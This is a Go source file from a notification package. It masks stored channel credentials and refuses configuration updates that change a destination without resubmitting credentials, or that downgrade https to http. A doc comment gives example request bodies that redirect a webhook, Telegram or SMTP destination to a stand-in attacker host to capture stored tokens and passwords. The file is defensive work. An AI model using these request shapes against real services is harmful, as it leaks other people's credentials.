package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for masked values. When the API echoes credentials
// back it replaces the real content with a value carrying this prefix, and the update
// endpoint treats any value with the prefix as "keep whatever is stored".
//
// A prefix rather than an empty string or a fixed constant, so a little identifying
// information can ride along (see MaskedValue) and the user can tell "which bot is this"
// without pasting the key again.
const MaskedPrefix = "__masked__"

// MaskedValue builds a masked value:
//
//	"__masked__"              the original is too short, give no hint at all
//	"__masked__:…ab12cd"      keep the last 6 characters as a hint
//
// Exposing only the last 6 characters is deliberate: a webhook URL's identifying part is
// at the end (the WeCom key, the Feishu bot id), while the prefix is identical across
// bots and useless for recognition. Six characters cannot reconstruct the credential but
// are enough for the configurer to recognise "that is my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked one (i.e. echoed by the API and not
// modified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the configuration with the channel's credential fields
// replaced by masked values.
//
// An unknown channel kind returns an empty map instead of the original configuration --
// better for the UI to show "configuration unavailable" than to hand back content that
// may contain credentials when the kind cannot be recognised. Non-credential fields are
// kept as-is so the UI can still display them.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures such as headers are masked as a single credential: judging
		// each subkey separately would require every channel to declare a second rule
		// for "which subkeys are credentials", far more complexity than it is worth.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination changed but the caller
// did not state an opinion about the credential fields". Returning it instead of quietly
// allowing or quietly dropping credentials is explained in PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys with no explicit statement
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "the destination (" + strings.Join(e.Changed, ", ") + ") changed, so the credential fields (" +
		strings.Join(e.Missing, ", ") + ") must be resubmitted as well: either give the new value, or " +
		"leave it explicitly empty to say the credential is no longer needed. The old credential only " +
		"applies to the old destination; carrying it over hands it to the new one."
}

// PrepareConfigUpdate merges a channel configuration and handles the security-sensitive
// "destination changed" case.
//
// It replaces a bare MergeConfig on the channel update path and closes a path that is
// demonstrably exploitable in practice: the destination (where messages go) and the
// credentials (what identity sends them) are two independent fields, and MergeConfig
// keeps the stored value for every key the request does not mention. So anyone able to
// PATCH a channel only has to **change the address and say nothing about the
// credentials** to make the server send the real stored credentials to an endpoint they
// control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  -> the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} -> /bot<realToken>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    -> username and password handed over after STARTTLS
//
// That path is completely silent, does not rely on redirects (so refusing cross-host
// redirects does not stop it), and defeats the very goal of this package's masking --
// "credentials are never echoed to the browser".
//
// Rule: as soon as any destination key is set to a new value, the caller must explicitly
// state an opinion about **every** credential key:
//   - give a new value -> use the new value
//   - pass an explicit empty string -> the field no longer needs a credential (keeps the
//     clearing semantics)
//   - echo back the masked value / omit the key entirely -> reject
//
// The third case is rejected because a "masked value" means exactly "reuse the old
// credential", and the old credential only applies to the old destination. Automatically
// dropping credentials is deliberately not done -- for optional credential fields
// (webhook headers, email password) that would silently turn into "no auth but the API
// still returns 200", which is harder to diagnose than an error. Better to make the
// operator type it once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel kind %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// A non-string credential value (webhook headers is an object) that carries the mask
	// literal means the caller stuffed the "keep the stored value" sentinel inside a
	// structure. MergeConfig only treats a *string with the prefix* as masked, so this
	// shape would be stored as a plain object -- the literal "__masked__" would really
	// land in the database and authentication would silently break with no error at all.
	// Reject it.
	//
	// This check must come **first**: when the address did not change the function returns
	// early, so putting it later would only cover the "address changed" path (the first
	// version made exactly that mistake and the tests caught it immediately).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that really changed. A masked value means "not changed".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// The address did not change, so do a plain merge (masked keeps the stored value,
		// empty clears, everything else overrides).
		return MergeConfig(stored, incoming), nil
	}

	// IN-19: an https→http scheme downgrade on a destination change is
	// rejected outright — even with credentials resubmitted, the new
	// cleartext endpoint would expose them (and a downgrade is the classic
	// shape of a confused-deputy edit). Applies to URL-shaped destination
	// values; non-URL destinations (SMTP host) have no scheme to downgrade.
	for _, key := range changed {
		storedStr, sok := stored[key].(string)
		incomingStr, iok := incoming[key].(string)
		if sok && iok && urlScheme(storedStr) == "https" && urlScheme(incomingStr) == "http" {
			return nil, fmt.Errorf("destination %s: refusing https→http scheme downgrade (stored scheme is https, new scheme is http); credentials must never be sent to a cleartext endpoint — use an https URL", key)
		}
	}

	// The address changed: every credential key needs an explicit statement.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects a masked sentinel embedded in a non-string structure.
//
// The masking mechanism assumes "the whole value is one string". Object fields such as
// webhook headers can only be masked as a whole (written as the string "__masked__") or
// submitted as a whole; stuffing the sentinel inside the object can neither express "keep
// it" nor avoid being stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("field %s contains the mask marker %q: this field can only be left empty as a whole to keep the stored value, or submitted as a whole with a new value; a mask placeholder must not be smuggled inside the structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// urlScheme extracts the lowercased scheme of a URL-shaped config value, or
// "" when the value has none (a bare host, a non-string destination).
func urlScheme(raw string) string {
	i := strings.Index(raw, "://")
	if i <= 0 {
		return ""
	}
	return strings.ToLower(strings.TrimSpace(raw[:i]))
}

// sameConfigValue compares two configuration values for equivalence. JSON serialisation
// is used so type differences are handled too -- the port submitted by the frontend is a
// number while the one read back from the database is a float64, and a plain == would
// call them different.
//
// "Blank" must be normalised before comparing: an empty string and "the key does not
// exist" are the same state in this configuration model, because MergeConfig treats an
// empty string as an explicit clear and deletes the key. Without normalisation, an
// optional destination field that is always left blank (Telegram's base_url is the only
// such field: blank means the official address) would take this path:
//
//	created with base_url:""  ->  first save has MergeConfig delete the key
//	-> second save: incoming is "", stored has no key, judged "the destination changed"
//	-> the credential is a masked value -> 400 "the destination changed, resubmit the credential fields"
//
// Every save after that fails unless the user pastes the Bot Token again, having changed
// nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a configuration value is "blank".
// The definition must match MergeConfig's clearing test (strings.TrimSpace(s) == ""),
// otherwise a gap appears where MergeConfig wants to delete and sameConfigValue sees a
// value.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, for updating channel configuration.
//
// Rules:
//   - incoming key with a masked value -> keep the stored value (the user did not touch
//     this field)
//   - incoming key with an empty string -> explicit clear, delete the key
//   - other keys -> override with the incoming value
//   - keys in stored that incoming does not mention -> keep (partial update semantics)
//
// Whether an empty string counts as "clear" needs stating: the frontend form submits
// unfilled fields as empty strings, and treating that as a real value would actually wipe
// fields whose meaning is "leave blank to keep the stored value". Explicit clearing is
// chosen here because the user has no other way to express "remove a field I set wrong"
// (distinguishing "not provided" from "provided as empty" would need a tri-state the UI
// does not use).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unchanged, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
